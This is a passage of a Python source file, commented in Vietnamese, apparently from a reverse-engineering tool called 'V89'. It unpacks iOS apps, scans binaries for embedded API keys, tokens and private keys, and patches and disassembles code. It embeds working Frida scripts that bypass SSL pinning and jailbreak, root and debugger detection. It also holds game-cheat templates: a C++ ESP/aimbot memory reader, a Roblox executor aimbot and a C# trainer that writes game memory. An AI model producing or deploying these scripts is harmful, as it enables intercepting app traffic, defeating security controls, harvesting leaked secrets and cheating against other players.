            apps = sorted({n.split("/")[1] for n in names if n.startswith("Payload/") and "/" in n[8:]})
            if apps:
                lines.append("  · app bundle: " + ", ".join(apps[:5]))
    return "\n".join(lines)


def unpack_ipa(path: Path, dest_root: Path) -> Dict[str, Any]:
    """Giải nén IPA, trả về app_path + binary chính."""
    result: Dict[str, Any] = {"app": None, "binary": None, "files": 0}
    out = dest_root / f"{path.stem}_{uuid.uuid4().hex[:6]}"
    out.mkdir(parents=True, exist_ok=True)
    with zipfile.ZipFile(path) as zf:
        # Chặn zip bomb: tổng uncompressed ≤ 2GB, ratio ≤ 200x.
        infos = zf.infolist()
        total_uncompressed = sum(i.file_size for i in infos)
        total_compressed = sum(i.compress_size for i in infos) or 1
        MAX_UNCOMPRESSED = 2 * 1024 * 1024 * 1024
        if total_uncompressed > MAX_UNCOMPRESSED:
            raise V89Error(
                f"zip bomb: tổng giải nén {human_bytes(total_uncompressed)} > 2GB"
            )
        if total_uncompressed / total_compressed > 200:
            raise V89Error(
                f"zip bomb: ratio {total_uncompressed / total_compressed:.0f}x > 200x"
            )
        zf.extractall(out)
        result["files"] = len(zf.namelist())
    payload = out / "Payload"
    if not payload.exists():
        return result
    app_dir = next(iter(sorted(p for p in payload.iterdir() if p.suffix == ".app")), None)
    if app_dir is None:
        return result
    result["app"] = str(app_dir)
    best: Optional[Path] = None
    best_size = 0
    for item in app_dir.iterdir():
        if not item.is_file() or item.suffix in (".plist", ".png", ".jpg", ".car", ".nib"):
            continue
        size = item.stat().st_size
        if size < 4096 or size <= best_size:
            continue
        with item.open("rb") as fh:
            head = fh.read(8)
        if detect_format(head).startswith("Mach-O"):
            best, best_size = item, size
    if best:
        result["binary"] = str(best)
    return result


# ═══════════════════════════════════════════════════════════════════════════════
# 11. STRINGS / SECRET HUNTER
# ═══════════════════════════════════════════════════════════════════════════════
def extract_strings(data: bytes, min_len: int = 6, limit: int = 400) -> List[str]:
    out: List[str] = []
    pattern = rb"[\x20-\x7e]{%d,}" % max(1, min_len)
    for match in re.finditer(pattern, data):
        out.append(match.group().decode("ascii", "replace"))
        if len(out) >= limit:
            break
    return out


SECRET_PATTERNS: Dict[str, str] = {
    "url": r"https?://[A-Za-z0-9._~:/?#\[\]@!$&'()*+,;=%-]{6,120}",
    "google_api_key": r"AIza[0-9A-Za-z_\-]{35}",
    "openai_key": r"sk-[A-Za-z0-9]{20,64}",
    "aws_key": r"AKIA[0-9A-Z]{16}",
    "jwt": r"eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}",
    "firebase": r"[a-z0-9\-]{4,30}\.firebaseio\.com",
    "firebase_project": r"projectId[\"']?\s*[:=]\s*[\"']([a-z0-9\-]{4,40})",
    "stripe": r"(?:sk|pk)_(?:live|test)_[A-Za-z0-9]{16,}",
    "bearer": r"Bearer\s+[A-Za-z0-9._\-]{16,}",
    "private_key": r"-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----",
    "revenuecat": r"appl_[A-Za-z0-9]{16,}",
    "endpoint_path": r"/(?:api|v[0-9])/[A-Za-z0-9_\-/{}.]{3,80}",
}


def hunt_secrets(data: bytes) -> Dict[str, List[str]]:
    text = data.decode("latin-1", "ignore")
    found: Dict[str, List[str]] = {}
    for name, pattern in SECRET_PATTERNS.items():
        hits: List[str] = []
        for match in re.finditer(pattern, text):
            value = match.group(0)[:200]
            if value not in hits:
                hits.append(value)
            if len(hits) >= 40:
                break
        if hits:
            found[name] = hits
    return found


def format_secrets(found: Dict[str, List[str]], source: str) -> str:
    if not found:
        return f"Không thấy secret nào trong <code>{html_escape(source)}</code>."
    lines = [f"🔎 <b>Secret trong {html_escape(source)}</b>"]
    for name, hits in found.items():
        lines.append(f"\n<b>{name}</b> ({len(hits)})")
        for value in hits[:12]:
            lines.append(f"  <code>{html_escape(value)}</code>")
    return "\n".join(lines)


# ═══════════════════════════════════════════════════════════════════════════════
# 12. PATCH / DISASM / ASSEMBLE
# ═══════════════════════════════════════════════════════════════════════════════
def parse_int(value: Any, default: int = 0) -> int:
    if value is None or value == "":
        return default
    if isinstance(value, int):
        return value
    text = str(value).strip().lower().replace("_", "")
    with contextlib.suppress(ValueError):
        return int(text, 16) if text.startswith("0x") else int(text, 0)
    return default


def hexdump(data: bytes, base: int = 0, width: int = 16) -> str:
    rows = []
    for i in range(0, len(data), width):
        chunk = data[i : i + width]
        hex_part = " ".join(f"{b:02x}" for b in chunk).ljust(width * 3 - 1)
        ascii_part = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
        rows.append(f"{base + i:08x}  {hex_part}  |{ascii_part}|")
    return "\n".join(rows)


def vaddr_to_offset(path: Path, vaddr: int) -> int:
    if HAS_LIEF:
        with contextlib.suppress(Exception):
            parsed = lief.parse(str(path))
            if parsed is not None:
                for seg in parsed.segments:
                    if seg.virtual_address <= vaddr < seg.virtual_address + seg.virtual_size:
                        return seg.file_offset + (vaddr - seg.virtual_address)
    # 2.3: lief thiếu cũng map được — parser Mach-O thuần Python trong rekit
    if _rekit is not None:
        with contextlib.suppress(Exception):
            data = path.read_bytes()
            off = _rekit.vaddr_to_offset(data, vaddr)
            if off is not None:
                return int(off)
        with contextlib.suppress(Exception):
            data = path.read_bytes()
            info = _rekit.macho_summary(data)
            if info.get("is_macho"):
                raise V89Error(
                    f"vaddr {vaddr:#x} không nằm trong segment nào của file "
                    f"(segments: {info.get('segments')}). Kiểm tra lại địa chỉ.")
    raise V89Error(
        f"Không map được vaddr {vaddr:#x} → file offset (truyền offset file thật, "
        "hoặc dùng file_info xem segment)."
    )


def patch_file(path: Path, offset: int, new_bytes: bytes, expect: Optional[bytes] = None,
               is_vaddr: bool = False) -> Dict[str, Any]:
    """2.3: vá byte CÓ KIỂM SOÁT (alignment / expect / vùng __text / backup)."""
    if _rekit is not None:
        res = _rekit.safe_patch_file(Path(path), int(offset), new_bytes, expect, is_vaddr)
        if not res.get("ok"):
            msg = res.get("error") or "patch bị từ chối"
            hint = res.get("hint")
            raise V89Error(msg + (f" | gợi ý: {hint}" if hint else ""))
        return {"offset": res["offset"], "before": res["before"],
                "after": res["after"], "backup": res.get("backup")}
    # fallback (không có rekit): vẫn giữ kiểm tra cơ bản
    real = vaddr_to_offset(path, offset) if is_vaddr else offset
    data = bytearray(path.read_bytes())
    if real < 0 or real + len(new_bytes) > len(data):
        raise V89Error(f"offset {real:#x} vượt quá kích thước file ({len(data)} bytes).")
    before = bytes(data[real : real + len(new_bytes)])
    if expect is not None and before != expect:
        raise V89Error(
            f"expect không khớp. Thực tế tại {real:#x}: {before.hex()} | mong đợi: {expect.hex()}"
        )
    data[real : real + len(new_bytes)] = new_bytes
    path.write_bytes(bytes(data))
    return {"offset": hex(real), "before": before.hex(), "after": new_bytes.hex()}


def disassemble_bytes(path: Path, offset: int, size: int = 96) -> str:
    if not HAS_CAPSTONE:
        return "Cần capstone: pip install capstone"
    data = path.read_bytes()[offset : offset + size]
    arch, mode = detect_arch(path)
    if not arch:
        return "Cần capstone: pip install capstone"
    md = capstone.Cs(arch, mode)  # type: ignore[attr-defined]
    fmt = detect_format(path.read_bytes()[:8])
    if fmt == "DEX":
        return ("DEX dùng bytecode Dalvik — capstone không decode được. "
                "Dùng jadx / baksmali để ra smali (xem tool apk_scan).")
    arch_name = {getattr(capstone, 'CS_ARCH_ARM64', -1): 'arm64',
                 getattr(capstone, 'CS_ARCH_ARM', -2): 'arm',
                 getattr(capstone, 'CS_ARCH_X86', -3): 'x86'}.get(arch, str(arch))
    lines = [f"; {path.name} @ {offset:#x} ({size} bytes) · arch={arch_name}"]
    with contextlib.suppress(Exception):
        for insn in md.disasm(data, offset):
            lines.append(f"{insn.address:08x}  {insn.mnemonic:<8} {insn.op_str}")
    return "\n".join(lines) if len(lines) > 1 else "Không disassemble được (arch chưa hỗ trợ)."


def assemble_asm(asm: str, arch: str = "arm64") -> bytes:
    if not HAS_KEYSTONE:
        raise V89Error("Cần keystone-engine: pip install keystone-engine")
    mapping = {
        "arm64": (keystone.KS_ARCH_ARM64, keystone.KS_MODE_LITTLE_ENDIAN),  # type: ignore[attr-defined]
        "arm": (keystone.KS_ARCH_ARM, keystone.KS_MODE_ARM),  # type: ignore[attr-defined]
        "x86": (keystone.KS_ARCH_X86, keystone.KS_MODE_32),  # type: ignore[attr-defined]
        "x64": (keystone.KS_ARCH_X86, keystone.KS_MODE_64),  # type: ignore[attr-defined]
    }
    key = arch.lower().strip()
    if key not in mapping:
        raise V89Error("arch phải là: arm64 / arm / x86 / x64")
    a, m = mapping[key]
    ks = keystone.Ks(a, m)  # type: ignore[attr-defined]
    encoding, _count = ks.asm(asm)
    return bytes(encoding or b"")


# ═══════════════════════════════════════════════════════════════════════════════
# 13. FRIDA STUDIO
# ═══════════════════════════════════════════════════════════════════════════════
FRIDA_SSL = """// V89 Frida — Bypass SSL Pinning (iOS + Android)
// frida -U -f <bundle_id> -l v89_ssl.js --no-pause
(function () {
  'use strict';
  if (ObjC.available) {
    var SecTrustEvaluate = Module.findExportByName('Security', 'SecTrustEvaluate');
    if (SecTrustEvaluate) {
      Interceptor.replace(SecTrustEvaluate, new NativeCallback(function (trust, result) {
        result.writeS32(1);
        return 0;
      }, 'int', ['pointer', 'pointer']));
      console.log('[+] SecTrustEvaluate hooked');
    }
    var SecTrustEvaluateWithError = Module.findExportByName('Security', 'SecTrustEvaluateWithError');
    if (SecTrustEvaluateWithError) {
      Interceptor.replace(SecTrustEvaluateWithError, new NativeCallback(function () {
        return 1;
      }, 'bool', ['pointer', 'pointer']));
      console.log('[+] SecTrustEvaluateWithError hooked');
    }
    try {
      var SecPolicyCreateSSL = Module.findExportByName('Security', 'SecPolicyCreateSSL');
      if (SecPolicyCreateSSL) {
        Interceptor.replace(SecPolicyCreateSSL, new NativeCallback(function () {
          return NULL;
        }, 'pointer', ['bool', 'pointer']));
      }
    } catch (e) { console.log('[-] policy hook: ' + e); }
  }
  if (Java.available) {
    Java.perform(function () {
      var TrustManagerImpl = Java.use('com.android.org.conscrypt.TrustManagerImpl');
      TrustManagerImpl.verifyChain.implementation = function (untrustedChain, trustAnchorChain, host, clientAuth, ocspData, tlsSctData) {
        console.log('[+] TrustManagerImpl bypass: ' + host);
        return untrustedChain;
      };
      try {
        var X509TrustManager = Java.use('javax.net.ssl.X509TrustManager');
        X509TrustManager.checkServerTrusted.implementation = function () { return; };
      } catch (e) {}
    });
  }
})();
"""

FRIDA_JB = """// V89 Frida — Bypass Jailbreak / Root / Debugger detection
(function () {
  'use strict';
  const FAKE_PATHS = ['/Applications/Cydia.app', '/Library/MobileSubstrate', '/usr/sbin/sshd',
                      '/etc/apt', '/private/var/lib/apt', '/bin/bash', '/usr/bin/ssh',
                      '/system/app/Superuser.apk', '/system/xbin/su', '/sbin/su'];
  if (ObjC.available) {
    const NSFileManager = ObjC.classes.NSFileManager;
    Interceptor.attach(NSFileManager['- fileExistsAtPath:'].implementation, {
      onEnter: function (args) { this.path = new ObjC.Object(args[2]).toString(); },
      onLeave: function (retval) {
        for (let i = 0; i < FAKE_PATHS.length; i++) {
          if (this.path.indexOf(FAKE_PATHS[i]) !== -1) { retval.replace(0); console.log('[+] hide ' + this.path); }
        }
      }
    });
    const urlCanOpen = ObjC.classes.UIApplication['- canOpenURL:'];
    if (urlCanOpen) {
      Interceptor.attach(urlCanOpen.implementation, {
        onEnter: function (args) { this.url = new ObjC.Object(args[2]).toString(); },
        onLeave: function (retval) {
          if (/cydia|sileo|zebra|substrate/.test(this.url)) { retval.replace(0); }
        }
      });
    }
    const sysctl = Module.findExportByName(null, 'sysctl');
    if (sysctl) {
      Interceptor.attach(sysctl, {
        onLeave: function () { /* P_TRACED */ }
      });
    }
  }
  if (Java.available) {
    Java.perform(function () {
      const Runtime = Java.use('java.lang.Runtime');
      Runtime.exec.overload('java.lang.String').implementation = function (cmd) {
        if (/su|magisk|busybox/.test(cmd)) { return this.exec('echo'); }
        return this.exec(cmd);
      };
    });
  }
})();
"""

FRIDA_DUMP = """// V89 Frida — Dump class + method (iOS ObjC / Android Java)
// frida -U -f <bundle> -l v89_dump.js
function dumpObjC() {
  if (!ObjC.available) return;
  const skip = /^(NS|UI|CA|CF|CG|__)/;
  const out = [];
  for (const name in ObjC.classes) {
    if (skip.test(name)) continue;
    const cls = ObjC.classes[name];
    const methods = cls.$ownMethods || [];
    if (!methods.length) continue;
    out.push('class ' + name + ' {');
    for (const m of methods) out.push('  ' + m);
    out.push('}');
  }
  send({ type: 'objc_dump', count: out.length, body: out.join('\\n') });
}
function dumpJava() {
  if (!Java.available) return;
  Java.perform(function () {
    const out = [];
    Java.enumerateLoadedClassesSync().forEach(function (name) {
      if (name.indexOf('com.') !== 0) return;
      try {
        const cls = Java.use(name);
        const methods = cls.class.getDeclaredMethods();
        if (!methods.length) return;
        out.push('class ' + name + ' {');
        methods.forEach(function (m) { out.push('  ' + m.toString()); });
        out.push('}');
      } catch (e) {}
    });
    send({ type: 'java_dump', count: out.length, body: out.join('\\n') });
  });
}
setTimeout(function () { dumpObjC(); dumpJava(); }, 800);
"""


def frida_hook_method(cls: str, method: str, ret_value: str = "true") -> str:
    return f"""// V89 Frida — hook {cls} -{method}
// frida -U -f <bundle> -l v89_hook.js
(function () {{
  'use strict';
  const TARGET = {{ cls: '{cls}', method: '{method}', ret: {ret_value} }};
  if (ObjC.available) {{
    const cls = ObjC.classes[TARGET.cls];
    if (!cls) {{ console.log('[-] không thấy class ' + TARGET.cls); return; }}
    const m = cls['- ' + TARGET.method] || cls['+ ' + TARGET.method];
    if (!m) {{ console.log('[-] không thấy method ' + TARGET.method); return; }}
    Interceptor.attach(m.implementation, {{
      onEnter: function (args) {{ console.log('[>] ' + TARGET.method + ' called'); }},
      onLeave: function (retval) {{
        console.log('[<] ' + TARGET.method + ' → ' + retval);
        try {{ retval.replace(TARGET.ret); }} catch (e) {{ console.log('[!] ' + e); }}
      }}
    }});
    console.log('[+] hooked ' + TARGET.cls + ' -' + TARGET.method);
  }}
  if (Java.available) {{
    Java.perform(function () {{
      try {{
        const cls = Java.use(TARGET.cls);
        cls[TARGET.method].implementation = function () {{
          console.log('[>] ' + TARGET.cls + '.' + TARGET.method);
          return TARGET.ret;
        }};
        console.log('[+] hooked java ' + TARGET.cls + '.' + TARGET.method);
      }} catch (e) {{ console.log('[-] ' + e); }}
    }});
  }}
}})();
"""


def frida_file_patch(binary_name: str, offsets: List[str]) -> str:
    hooks = "\n".join(
        f"  try {{ Interceptor.replace(base.add({off}), new NativeCallback(function () "
        f"{{ return 1; }}, 'int', [])); console.log('[+] patched {off}'); }} "
        f"catch (e) {{ console.log('[-] {off}: ' + e); }}"
        for off in offsets[:20]
    )
    return f"""// V89 Frida — patch hàm tại offset (từ disassembly)
(function () {{
  const NAME = '{binary_name}';
  const mod = Process.findModuleByName(NAME) || Process.enumerateModules()[0];
  const base = mod.base;
  console.log('[i] base = ' + base + ' (' + mod.name + ')');
{hooks}
}})();
"""


async def ensure_frida_gadget(card: Optional["Card"] = None) -> Optional[Path]:
    """Tải FridaGadget lazy (không block lúc import).

    2.3: sửa crash 'ClientSession._request() got an unexpected keyword argument
    follow_redirects' — follow_redirects chỉ truyền ở client, và nếu bản httpx
    lạ không nhận thì retry không có kw; thêm fallback requests + kiểm tra gzip.
    """
    if GADGET_PATH.exists() and GADGET_PATH.stat().st_size > 1024:
        return GADGET_PATH
    import gzip as _gzip

    def _decode(content: bytes) -> Optional[bytes]:
        if not content:
            return None
        if content[:2] == b"\x1f\x8b":
            try:
                return _gzip.decompress(content)
            except Exception:
                return None
        return content

    try:
        if card:
            await card.log("tải FridaGadget.dylib …")
        content: Optional[bytes] = None
        try:
            async with httpx.AsyncClient(timeout=90) as client:
                resp = await client.get(FRIDA_GADGET_URL, follow_redirects=True)
                if resp.status_code == 200:
                    content = resp.content
        except TypeError:
            # httpx lạ không nhận follow_redirects ở request → client-level
            async with httpx.AsyncClient(timeout=90, follow_redirects=True) as client:
                resp = await client.get(FRIDA_GADGET_URL)
                if resp.status_code == 200:
                    content = resp.content
        if not content:
            with contextlib.suppress(Exception):
                r = requests.get(FRIDA_GADGET_URL, timeout=90, allow_redirects=True)
                if r.status_code == 200:
                    content = r.content
        data = _decode(content or b"")
        if not data or len(data) < 1024:
            log.warning("FridaGadget download failed: rỗng / không phải gzip (%s)",
                        len(content or b""))
            return None
        GADGET_PATH.write_bytes(data)
        return GADGET_PATH
    except Exception as exc:  # noqa: BLE001
        log.warning("FridaGadget download failed: %s", exc)
        return None


# ═══════════════════════════════════════════════════════════════════════════════
# 14. GAME MENU TEMPLATES (C++ overlay / Lua Roblox / C# trainer)
# ═══════════════════════════════════════════════════════════════════════════════
TEMPLATE_CPP_OVERLAY = r"""// V89 — External ESP/Aimbot overlay skeleton (Win32 GDI, x64)
// Build: x86_64-w64-mingw32-g++ -O2 -static -o cheat.exe main.cpp -lgdi32 -luser32
#include <windows.h>
#include <tlhelp32.h>
#include <stdint.h>
#include <stdio.h>
#include <math.h>
#include <vector>

struct Vec3 { float x, y, z; };

static HWND  g_overlay = nullptr;
static DWORD g_pid = 0;
static HANDLE g_proc = nullptr;
static uintptr_t g_base = 0;
static SIZE_T g_size = 0;

static bool g_esp = true;
static bool g_aim = false;
static float g_smooth = 8.0f;

// ---- process helpers -------------------------------------------------------
static DWORD find_pid(const wchar_t* exe) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe{ sizeof(pe) };
    DWORD pid = 0;
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, exe) == 0) { pid = pe.th32ProcessID; break; }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

static uintptr_t module_base(DWORD pid, const wchar_t* name) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    MODULEENTRY32W me{ sizeof(me) };
    uintptr_t base = 0;
    if (Module32FirstW(snap, &me)) {
        do {
            if (_wcsicmp(me.szModule, name) == 0) { base = (uintptr_t)me.modBaseAddr; g_size = me.modBaseSize; break; }
        } while (Module32NextW(snap, &me));
    }
    CloseHandle(snap);
    return base;
}

template <typename T>
static T rpm(uintptr_t addr) {
    T value{};
    ReadProcessMemory(g_proc, (LPCVOID)addr, &value, sizeof(T), nullptr);
    return value;
}

// ---- pattern scan ----------------------------------------------------------
static uintptr_t pattern_scan(uintptr_t start, SIZE_T size, const uint8_t* pat, const char* mask) {
    if (!g_proc || !start || !size) return 0;
    std::vector<uint8_t> buf(size);
    SIZE_T read = 0;
    if (!ReadProcessMemory(g_proc, (LPCVOID)start, buf.data(), size, &read)) return 0;
    size_t len = strlen(mask);
    for (SIZE_T i = 0; i + len < read; ++i) {
        bool ok = true;
        for (size_t j = 0; j < len; ++j) {
            if (mask[j] == 'x' && buf[i + j] != pat[j]) { ok = false; break; }
        }
        if (ok) return start + i;
    }
    return 0;
}

// ---- overlay ---------------------------------------------------------------
static LRESULT CALLBACK wnd_proc(HWND hwnd, UINT msg, WPARAM wp, LPARAM lp) {
    switch (msg) {
        case WM_DESTROY: PostQuitMessage(0); return 0;
        case WM_KEYDOWN:
            if (wp == VK_F1) g_esp = !g_esp;
            if (wp == VK_F2) g_aim = !g_aim;
            if (wp == VK_END) PostQuitMessage(0);
            return 0;
        case WM_PAINT: {
            PAINTSTRUCT ps;
            HDC hdc = BeginPaint(hwnd, &ps);
            SetBkMode(hdc, TRANSPARENT);
            SetTextColor(hdc, RGB(0, 255, 120));
            wchar_t info[256];
            _snwprintf_s(info, 256, _TRUNCATE,
                         L"V89 | PID %lu base 0x%llX | F1 ESP %s | F2 AIM %s | END quit",
                         g_pid, (unsigned long long)g_base,
                         g_esp ? L"ON" : L"OFF", g_aim ? L"ON" : L"OFF");
            TextOutW(hdc, 20, 20, info, (int)wcslen(info));
            EndPaint(hwnd, &ps);
            return 0;
        }
    }
    return DefWindowProcW(hwnd, msg, wp, lp);
}

int WINAPI wWinMain(HINSTANCE inst, HINSTANCE, PWSTR, int) {
    // 1) đổi tên exe game tại đây
    const wchar_t* GAME = L"game.exe";
    g_pid = find_pid(GAME);
    if (!g_pid) { MessageBoxW(nullptr, L"Không tìm thấy process game. Sửa GAME trong code.", L"V89", MB_ICONERROR); return 1; }
    g_proc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, g_pid);
    if (!g_proc) { MessageBoxW(nullptr, L"OpenProcess thất bại (chạy admin).", L"V89", MB_ICONERROR); return 1; }
    g_base = module_base(g_pid, GAME);

    WNDCLASSEXW wc{ sizeof(wc) };
    wc.lpfnWndProc = wnd_proc;
    wc.hInstance = inst;
    wc.hCursor = LoadCursor(nullptr, IDC_ARROW);
    wc.hbrBackground = (HBRUSH)GetStockObject(BLACK_BRUSH);
    wc.lpszClassName = L"V89Overlay";
    RegisterClassExW(&wc);

    int w = GetSystemMetrics(SM_CXSCREEN), h = GetSystemMetrics(SM_CYSCREEN);
    g_overlay = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TRANSPARENT | WS_EX_LAYERED,
                                L"V89Overlay", L"V89", WS_POPUP, 0, 0, w, h,
                                nullptr, nullptr, inst, nullptr);
    SetLayeredWindowAttributes(g_overlay, RGB(0, 0, 0), 0, LWA_COLORKEY);
    ShowWindow(g_overlay, SW_SHOW);

    // 2) vòng lặp đọc memory game — thay offset/world bằng giá trị thật của bạn
    MSG msg{};
    while (msg.message != WM_QUIT) {
        while (PeekMessageW(&msg, nullptr, 0, 0, PM_REMOVE)) {
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }
        if (g_base) {
            uintptr_t world = rpm<uintptr_t>(g_base + 0x0); // TODO: offset world
            if (world) {
                uintptr_t local = rpm<uintptr_t>(world + 0x0); // TODO: offset local player
                if (local) {
                    Vec3 pos = rpm<Vec3>(local + 0x0); // TODO: offset position
                    (void)pos;
                }
            }
        }
        InvalidateRect(g_overlay, nullptr, TRUE);
        Sleep(8);
    }
    CloseHandle(g_proc);
    return 0;
}
"""

TEMPLATE_LUA_ROBLOX = r"""-- V89 — Roblox menu + ESP + Aimbot (executor script)
-- Chạy trong executor có hỗ trợ: game:GetService, Drawing, runservice
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local LocalPlayer = Players.LocalPlayer
local Camera = workspace.CurrentCamera

local cfg = { esp = true, aim = false, team = true, fov = 150, smooth = 0.25 }

local gui = Instance.new("ScreenGui")
gui.Name = "V89Menu"
gui.ResetOnSpawn = false
gui.Parent = game.CoreGui

local frame = Instance.new("Frame")
frame.Size = UDim2.new(0, 220, 0, 210)
frame.Position = UDim2.new(0, 20, 0, 20)
frame.BackgroundColor3 = Color3.fromRGB(18, 18, 22)
frame.BorderSizePixel = 0
frame.Active = true
frame.Draggable = true
frame.Parent = gui

local title = Instance.new("TextLabel")
title.Size = UDim2.new(1, 0, 0, 28)
title.BackgroundColor3 = Color3.fromRGB(0, 140, 90)
title.BorderSizePixel = 0
title.Text = "V89 | MENU"
title.TextColor3 = Color3.new(1, 1, 1)
title.Font = Enum.Font.GothamBold
title.TextSize = 14
title.Parent = frame

local function makeToggle(name, key, y)
    local btn = Instance.new("TextButton")
    btn.Size = UDim2.new(1, -20, 0, 30)
    btn.Position = UDim2.new(0, 10, 0, y)
    btn.BackgroundColor3 = Color3.fromRGB(32, 32, 40)
    btn.BorderSizePixel = 0
    btn.TextColor3 = Color3.new(1, 1, 1)
    btn.Font = Enum.Font.Gotham
    btn.TextSize = 13
    btn.Parent = frame
    local function refresh()
        btn.Text = string.format("%s: %s", name, cfg[key] and "ON" or "OFF")
        btn.BackgroundColor3 = cfg[key] and Color3.fromRGB(0, 120, 80) or Color3.fromRGB(32, 32, 40)
    end
    btn.MouseButton1Click:Connect(function() cfg[key] = not cfg[key]; refresh() end)
    refresh()
    return btn
end

makeToggle("ESP Box", "esp", 40)
makeToggle("Aimbot", "aim", 78)
makeToggle("Team Check", "team", 116)

-- ESP: vẽ box bằng Drawing (executor có Drawing API)
local boxes = {}
local function cleanup()
    for _, d in pairs(boxes) do pcall(function() d:Remove() end) end
    boxes = {}
end

local function newBox()
    local b = { box = Drawing.new("Square"), name = Drawing.new("Text") }
    b.box.Thickness = 1
    b.box.Color = Color3.fromRGB(0, 255, 120)
    b.box.Filled = false
    b.name.Size = 14
    b.name.Center = true
    b.name.Outline = true
    b.name.Color = Color3.fromRGB(255, 255, 255)
    return b
end

local function worldToScreen(v3)
    local sp, onScreen = Camera:WorldToViewportPoint(v3)
    return Vector2.new(sp.X, sp.Y), onScreen
end

RunService.RenderStepped:Connect(function()
    if not cfg.esp then return cleanup() end
    local idx = 0
    for _, plr in pairs(Players:GetPlayers()) do
        if plr ~= LocalPlayer and plr.Character then
            local hrp = plr.Character:FindFirstChild("HumanoidRootPart")
            local hum = plr.Character:FindFirstChildOfClass("Humanoid")
            if hrp and hum and hum.Health > 0 then
                if not (cfg.team and plr.Team == LocalPlayer.Team and LocalPlayer.Team ~= nil) then
                    local pos, onScreen = worldToScreen(hrp.Position)
                    idx += 1
                    local box = boxes[idx] or newBox()
                    boxes[idx] = box
                    if onScreen then
                        local dist = (Camera.CFrame.Position - hrp.Position).Magnitude
                        local h = math.clamp(1200 / dist, 10, 220)
                        box.box.Size = Vector2.new(h / 2, h)
                        box.box.Position = pos - Vector2.new(h / 4, h / 2)
                        box.box.Visible = true
                        box.name.Text = string.format("%s [%dm]", plr.Name, math.floor(dist))
                        box.name.Position = pos - Vector2.new(0, h / 2 + 16)
                        box.name.Visible = true
                    else
                        box.box.Visible = false
                        box.name.Visible = false
                    end
                end
            end
        end
    end
    for i = idx + 1, #boxes do
        boxes[i].box.Visible = false
        boxes[i].name.Visible = false
    end
end)

-- Aimbot: xoay camera về target gần tâm
RunService.RenderStepped:Connect(function()
    if not cfg.aim then return end
    local closest, bestDist = nil, cfg.fov
    local center = Vector2.new(Camera.ViewportSize.X / 2, Camera.ViewportSize.Y / 2)
    for _, plr in pairs(Players:GetPlayers()) do
        if plr ~= LocalPlayer and plr.Character then
            local hrp = plr.Character:FindFirstChild("HumanoidRootPart")
            local hum = plr.Character:FindFirstChildOfClass("Humanoid")
            if hrp and hum and hum.Health > 0 and hrp.Parent:FindFirstChildOfClass("ForceField") == nil then
                local sp, onScreen = Camera:WorldToViewportPoint(hrp.Position)
                if onScreen then
                    local d = (Vector2.new(sp.X, sp.Y) - center).Magnitude
                    if d < bestDist then bestDist, closest = d, hrp end
                end
            end
        end
    end
    if closest then
        local target = CFrame.new(Camera.CFrame.Position, closest.Position)
        Camera.CFrame = Camera.CFrame:Lerp(target, cfg.smooth)
    end
end)

print("[V89] menu loaded")
"""

TEMPLATE_CS_TRAINER = r"""// V89 — C# trainer skeleton (đọc/ghi memory game, menu console)
// Build: mcs -out:trainer.exe Trainer.cs
using System;
using System.Diagnostics;
using System.Runtime.InteropServices;

class V89Trainer
{
    [DllImport("kernel32.dll", SetLastError = true)]
    static extern IntPtr OpenProcess(uint access, bool inherit, int pid);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool ReadProcessMemory(IntPtr h, IntPtr addr, byte[] buf, int size, out IntPtr read);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool WriteProcessMemory(IntPtr h, IntPtr addr, byte[] buf, int size, out IntPtr written);

    const uint PROCESS_ALL_ACCESS = 0x1F0FFF;

    static IntPtr handle;
    static IntPtr moduleBase;

    static IntPtr ReadPtr(IntPtr addr)
    {
        byte[] buf = new byte[8];
        IntPtr read;
        ReadProcessMemory(handle, addr, buf, 8, out read);
        return (IntPtr)BitConverter.ToInt64(buf, 0);
    }

    static int ReadInt(IntPtr addr)
    {
        byte[] buf = new byte[4];
        IntPtr read;
        ReadProcessMemory(handle, addr, buf, 4, out read);
        return BitConverter.ToInt32(buf, 0);
    }

    static void WriteInt(IntPtr addr, int value)
    {
        IntPtr written;
        WriteProcessMemory(handle, addr, BitConverter.GetBytes(value), 4, out written);
    }

    static void Main(string[] args)
    {
        string exe = args.Length > 0 ? args[0] : "game";
        var procs = Process.GetProcessesByName(exe);
        if (procs.Length == 0)
        {
            Console.WriteLine("[!] không thấy process " + exe);
            return;
        }
        var proc = procs[0];
        handle = OpenProcess(PROCESS_ALL_ACCESS, false, proc.Id);
        moduleBase = proc.MainModule.BaseAddress;
        Console.WriteLine("[+] " + proc.ProcessName + " pid=" + proc.Id + " base=0x" + moduleBase.ToInt64().ToString("X"));

        // TODO: thay offset thật của game
        IntPtr healthBase = IntPtr.Add(moduleBase, 0x0);
        while (true)
        {
            Console.WriteLine("\n 1) Xem HP   2) Set HP 9999   3) Thoát");
            Console.Write(" > ");
            var choice = Console.ReadLine();
            if (choice == "1")
            {
                var ptr = ReadPtr(healthBase);
                if (ptr != IntPtr.Zero) Console.WriteLine("HP = " + ReadInt(ptr));
                else Console.WriteLine("[!] pointer null — kiểm tra offset");
            }
            else if (choice == "2")
            {
                var ptr = ReadPtr(healthBase);
                if (ptr != IntPtr.Zero) { WriteInt(ptr, 9999); Console.WriteLine("[+] đã ghi 9999"); }
            }
            else break;
        }
    }
}
"""

TEMPLATES: Dict[str, Dict[str, Any]] = {
    "cpp_overlay": {
        "label": "🎯 C++ ESP/Aimbot overlay (Win x64)",
        "language": "cpp",
        "target": "exe",
        "entry": "main.cpp",
        "code": TEMPLATE_CPP_OVERLAY,
        "libs": ["-lgdi32", "-luser32"],
    },
    "lua_roblox": {
        "label": "🌙 Lua Roblox menu + ESP + Aimbot",
